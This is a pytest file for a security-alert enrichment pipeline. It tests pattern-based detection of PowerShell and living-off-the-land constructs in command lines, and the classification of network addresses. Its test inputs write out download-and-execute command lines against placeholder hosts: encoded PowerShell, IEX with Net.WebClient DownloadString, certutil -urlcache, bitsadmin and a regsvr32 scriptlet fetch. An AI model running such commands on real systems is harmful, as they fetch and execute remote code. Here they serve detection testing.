"""Tests for the command-text and network enrichers (step 2.9b): K6 and K8.

Two tests here exist because of bugs the framework caught, and both are the same
mistake in different clothes: a statement that describes the text one way while its
assertion checks the text another way.

  test_case_insensitivity_lives_inside_the_pattern_string - the enricher compiled
  its patterns with re.IGNORECASE, but an assertion carries only the pattern STRING,
  so the verifier re-compiled it case-sensitively and `-nop` stopped matching `-noP`.

  test_a_quoted_span_is_checkable_against_the_raw_field - a statement is one line, so
  the quoted span has its whitespace normalised; one command line in this corpus is
  `-enc  SQBG...` with two spaces, and a normalised quote is not a substring of the
  raw value.
"""

from __future__ import annotations

import collections
import re

import pytest

from corpus.models import Alert
from enrich import base, canon, paths, refs
from enrich.enrichers.command import (
    FIELD_PHRASES,
    PATTERNS,
    CommandLineEnricher,
    NetworkIndicatorEnricher,
    classify_address,
    url_host,
    whitespace_tolerant,
)
from enrich.evaluate import EmptyReferenceStore, evaluate
from enrich.fields import FieldReport
from enrich.models import SafeAlert

ENCODED = ("\"C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe\" "
           "-noP -sta -w 1 -enc  SQBGACgAJABQAFMAVgBFAHIAcwBJAG8ATgBUAGEAQgBMAGUALgBQAFMA")


def a_context(**event):
    alert = SafeAlert(
        alert_id="A-000000000001",
        rule={"rule_id": "r1", "title": "Something Fired", "level": "medium", "tags": ()},
        timestamp="2020-07-22T03:27:53Z",
        host="WORKSTATION5.example.local",
        user="EXAMPLE\\someone",
        event=event or {"CommandLine": "cmd.exe /c echo hello"},
    )
    return base.EnricherContext(alert=alert, field_report=FieldReport((), (), (), (), (), ()))


def items(enricher, ctx):
    result = base.run_one(enricher, ctx)
    assert result.ok, result.problems
    return list(result.candidates)


def said(enricher, ctx):
    return [candidate.statement for candidate in items(enricher, ctx)]


# --------------------------------------------------------------------------- #
# The pattern table itself
# --------------------------------------------------------------------------- #

def test_every_pattern_declares_a_key_a_regex_and_a_meaning():
    assert PATTERNS
    keys = [pattern.key for pattern in PATTERNS]
    assert len(set(keys)) == len(keys), "duplicate pattern key"
    for pattern in PATTERNS:
        assert pattern.means.strip()
        assert pattern.regex.pattern.startswith("(?i)")


def test_no_pattern_says_a_construct_is_suspicious():
    """A pattern describes what a construct IS. Whether it is suspicious here is the
    model's judgement, made against the whole bundle including K2's false positives."""
    banned = ("suspicious", "malicious", "attack", "adversar", "evil", "threat")
    for pattern in PATTERNS:
        lowered = pattern.means.lower()
        for word in banned:
            assert word not in lowered, f"{pattern.key} says {word!r}"


def test_case_insensitivity_lives_inside_the_pattern_string():
    """The re.IGNORECASE flag is lost when a pattern string is handed to an assertion.
    With (?i) in the string, the pattern the enricher ran and the pattern the verifier
    re-runs are the same characters."""
    for pattern in PATTERNS:
        recompiled = re.compile(pattern.regex.pattern)  # no flags, as a verifier would
        assert recompiled.flags & re.IGNORECASE, pattern.key


def test_a_subsumed_pattern_names_a_real_pattern():
    keys = {pattern.key for pattern in PATTERNS}
    for pattern in PATTERNS:
        if pattern.subsumed_by:
            assert pattern.subsumed_by in keys, pattern.key


def test_every_scanned_field_has_a_declared_phrase():
    from enrich.enrichers.command import OWN_TEXT_FIELDS, PARENT_TEXT_FIELDS

    for field in OWN_TEXT_FIELDS + PARENT_TEXT_FIELDS:
        assert field in FIELD_PHRASES, field


@pytest.mark.parametrize("text", ["-enc  SQBG", "one  two\nthree", "plain"])
def test_whitespace_tolerant_matches_the_original_spacing(text):
    assert re.search(whitespace_tolerant(" ".join(text.split())), text)


# --------------------------------------------------------------------------- #
# K6 matching
# --------------------------------------------------------------------------- #

@pytest.mark.parametrize("key,command", [
    ("encoded_command", "powershell -enc SQBGACgAJABQAFMAVgBFAHIAcwBJAG8ATgBUAGEA"),
    ("hidden_window", "powershell -w hidden -c x"),
    ("hidden_window", "powershell -WindowStyle Hidden -c x"),
    ("no_profile", "powershell -noP -c x"),
    ("non_interactive", "powershell -NonInteractive -c x"),
    ("execution_policy_bypass", "powershell -ExecutionPolicy Bypass -f x.ps1"),
    ("escape_in_identifier", 'powershell "GETFIe`Ld"'),
    ("url", "regsvr32 /i:http://10.10.10.5:8444/launcher.sct scrobj.dll"),
    ("unc_path", "cmd /c copy \\\\fileserver\\share\\tool.exe ."),
    ("invoke_expression", "powershell IEX (New-Object Net.WebClient)"),
    ("web_download", "powershell (New-Object Net.WebClient).DownloadString('http://x/y')"),
    ("certutil_transfer", "certutil -urlcache -split -f http://x/y z.exe"),
    ("bitsadmin_transfer", "bitsadmin /transfer job http://x/y c:\\y"),
])
def test_each_declared_pattern_matches_the_construct_it_describes(key, command):
    statements = said(CommandLineEnricher(), a_context(CommandLine=command))
    pattern = next(p for p in PATTERNS if p.key == key)
    assert any(pattern.means[:40] in s for s in statements), (key, statements)


def test_an_ordinary_command_line_matches_nothing():
    assert items(CommandLineEnricher(), a_context(CommandLine="cmd.exe /c echo hello")) == []


def test_the_base64_run_is_not_restated_when_it_is_an_encoded_command_argument():
    """Two items for one construct would let a model count the same fact twice."""
    statements = said(CommandLineEnricher(), a_context(CommandLine=ENCODED))
    assert sum(1 for s in statements if "base64 characters" in s) == 0
    assert sum(1 for s in statements if "-EncodedCommand" in s) == 1


def test_a_base64_run_on_its_own_is_still_reported():
    blob = "A" * 20 + "a" * 20 + "0" * 10
    statements = said(CommandLineEnricher(), a_context(ScriptBlockText=f"$x = '{blob}'"))
    assert any("base64 characters" in s for s in statements)


def test_the_parent_command_line_is_a_separate_group():
    """The same construct in both is two facts: they are two different processes."""
    ctx = a_context(CommandLine=ENCODED, ParentCommandLine=ENCODED)
    statements = said(CommandLineEnricher(), ctx)
    assert sum(1 for s in statements if s.startswith("The command line")) >= 1
    assert sum(1 for s in statements if s.startswith("The parent process's command line")) >= 1


def test_one_construct_twice_in_one_group_is_one_item():
    ctx = a_context(CommandLine="powershell -noP -c x", Payload="powershell -noP -c y")
    statements = said(CommandLineEnricher(), ctx)
    assert sum(1 for s in statements if "-NoProfile" in s) == 1


def test_a_field_is_named_by_its_declared_phrase():
    statements = said(CommandLineEnricher(), a_context(ScriptBlockText="IEX $x"))
    assert any(s.startswith("The logged PowerShell script block") for s in statements)


def test_a_huge_span_states_its_length_instead_of_quoting_it_all():
    """Quoting a truncated 1,900-character base64 run says nothing."""
    ctx = a_context(CommandLine="powershell -enc " + "SQBGACgAJABQAFMAVgBF" * 100)
    statements = [s for s in said(CommandLineEnricher(), ctx) if "-EncodedCommand" in s]
    assert len(statements) == 1
    assert "characters long and begins" in statements[0]
    assert len(statements[0]) <= 300
    assert statements[0].count("...") == 1


def test_a_quoted_span_is_checkable_against_the_raw_field():
    """The two-spaces bug: a statement normalises whitespace, the assertion must still
    hold against the raw value."""
    ctx = a_context(CommandLine=ENCODED)
    for candidate in items(CommandLineEnricher(), ctx):
        for assertion in candidate.assertions:
            verdict = evaluate(assertion, ctx.alert, EmptyReferenceStore())
            assert verdict.ok, (assertion, verdict.detail)


# --------------------------------------------------------------------------- #
# K8 network
# --------------------------------------------------------------------------- #

@pytest.mark.parametrize("raw,expected", [
    ("127.0.0.1", "a loopback address"),
    ("10.10.10.5", "a private address (RFC 1918 and related ranges)"),
    ("192.168.1.1", "a private address (RFC 1918 and related ranges)"),
    ("169.254.1.1", "a link-local address"),
    ("224.0.0.1", "a multicast address"),
    ("8.8.8.8", "a public address"),
])
def test_addresses_are_classified_offline(raw, expected):
    classified = classify_address(raw)
    assert classified is not None and classified[0] == expected


@pytest.mark.parametrize("raw", ["raw.githubusercontent.com", "not an address", "999.1.1.1", ""])
def test_a_name_is_not_classified_as_an_address(raw):
    assert classify_address(raw) is None


@pytest.mark.parametrize("url,host", [
    ("http://10.10.10.5:8444/launcher.sct", "10.10.10.5"),
    ("https://raw.githubusercontent.com/a/b", "raw.githubusercontent.com"),
    ("http://user:pw@example.com:80/x", "example.com"),
    ("http://[2001:db8::1]:8080/x", "2001:db8::1"),
])
def test_url_host_extraction(url, host):
    assert url_host(url) == host


def test_a_recorded_connection_becomes_an_endpoint_item():
    ctx = a_context(CommandLine="x", DestinationIp="10.10.10.5", DestinationPort="8444",
                    Protocol="tcp", Initiated="true")
    statements = said(NetworkIndicatorEnricher(), ctx)
    assert any("remote endpoint is 10.10.10.5 port 8444" in s for s in statements)
    assert any("used tcp and this host opened the connection" in s for s in statements)


def test_an_inbound_connection_is_described_as_inbound():
    ctx = a_context(CommandLine="x", Protocol="tcp", Initiated="false")
    assert any("the connection was opened towards this host" in s
               for s in said(NetworkIndicatorEnricher(), ctx))


def test_a_url_in_the_command_text_is_reported_with_its_host_classified():
    ctx = a_context(CommandLine="regsvr32 /i:http://10.10.10.5:8444/launcher.sct scrobj.dll")
    statements = said(NetworkIndicatorEnricher(), ctx)
    assert any("contains the URL http://10.10.10.5:8444/launcher.sct" in s for s in statements)
    assert any("10.10.10.5" in s and "private address" in s for s in statements)


def test_a_named_host_is_reported_as_unresolved_rather_than_guessed_at():
    ctx = a_context(CommandLine="powershell iwr https://raw.githubusercontent.com/a/b")
    statements = said(NetworkIndicatorEnricher(), ctx)
    assert any("is a name rather than an address" in s and "resolves no names" in s
               for s in statements)


def test_the_logon_source_address_is_reported():
    ctx = a_context(CommandLine="x", IpAddress="1.2.3.4")
    assert any("records 1.2.3.4 as the address it came from" in s
               for s in said(NetworkIndicatorEnricher(), ctx))


def test_nothing_network_is_claimed_for_an_event_with_no_addresses():
    assert items(NetworkIndicatorEnricher(), a_context(CommandLine="cmd /c echo hi")) == []


# --------------------------------------------------------------------------- #
# Against the real corpus
# --------------------------------------------------------------------------- #

def references_built() -> bool:
    return all((paths.REFERENCE / f"{n}.json").is_file() for n in ("rules", "attack"))


needs_references = pytest.mark.skipif(
    not references_built(), reason="reference data not built - run: python -m enrich refs")


def all_namespaces_built() -> bool:
    """The whole registry needs the baseline index too. A missing namespace makes the
    build FAIL rather than quietly drop K10 and K11, which is the intended behaviour -
    so these tests need every namespace present, not just the ones they use."""
    return all((paths.REFERENCE / f"{n}.json").is_file()
               for n in ("rules", "attack", "baseline"))


needs_all_namespaces = pytest.mark.skipif(
    not all_namespaces_built(),
    reason="not every reference namespace is built - run: python -m enrich refs")


def corpus_alerts():
    return [Alert.model_validate_json(line)
            for path in (paths.ALERTS_REAL, paths.ALERTS_LOOKALIKE)
            for line in path.read_text(encoding="utf-8").splitlines() if line.strip()]


def registered():
    return [CommandLineEnricher(), NetworkIndicatorEnricher()]


def test_every_alert_produces_accepted_command_evidence():
    failures = []
    for alert in corpus_alerts():
        report = base.run_all(registered(), base.context_for(alert))
        if not report.ok:
            failures.append((alert.alert_id, report.problems[:2]))
    assert not failures, failures[:3]


def test_three_declared_patterns_do_not_occur_in_this_corpus():
    """They are kept anyway. Removing a documented construct because this particular
    corpus lacks it would be fitting the table to the corpus - the same mistake as
    fitting it to the labels, in the other direction. The zero is a fact about the
    data, and it belongs in the datasheet."""
    hits = collections.Counter()
    for alert in corpus_alerts():
        for candidate in base.run_all(registered(), base.context_for(alert)).candidates:
            for pattern in PATTERNS:
                if pattern.means[:40] in candidate.statement:
                    hits[pattern.key] += 1
    never = sorted(p.key for p in PATTERNS if not hits[p.key])
    assert never == ["certutil_transfer", "execution_policy_bypass", "unc_path"], never


def test_the_patterns_that_do_fire_fire_often_enough_to_matter():
    hits = collections.Counter()
    for alert in corpus_alerts():
        for candidate in base.run_all(registered(), base.context_for(alert)).candidates:
            for pattern in PATTERNS:
                if pattern.means[:40] in candidate.statement:
                    hits[pattern.key] += 1
    assert hits["encoded_command"] >= 20
    assert hits["hidden_window"] >= 20
    assert hits["url"] >= 10


@needs_all_namespaces
def test_the_whole_registry_stays_within_the_statement_contract():
    from enrich import enrichers

    store = refs.Store()
    for alert in corpus_alerts():
        report = base.run_all(enrichers.all_enrichers(), base.context_for(alert, refs=store))
        assert report.ok, (alert.alert_id, report.problems[:2])
        for candidate in report.candidates:
            assert 10 <= len(candidate.statement) <= 300
            assert "\n" not in candidate.statement


@needs_all_namespaces
def test_bundles_remain_reproducible_and_distinct():
    from enrich import enrichers

    store = refs.Store()
    hashes = {}
    for alert in corpus_alerts():
        ctx = base.context_for(alert, refs=store)
        report = base.run_all(enrichers.all_enrichers(), ctx)
        first = canon.bundle_hash(canon.build_bundle(ctx.alert, report.candidates))
        second = canon.bundle_hash(canon.build_bundle(ctx.alert, report.candidates))
        assert first == second
        hashes[alert.alert_id] = first
    assert len(set(hashes.values())) == len(hashes)
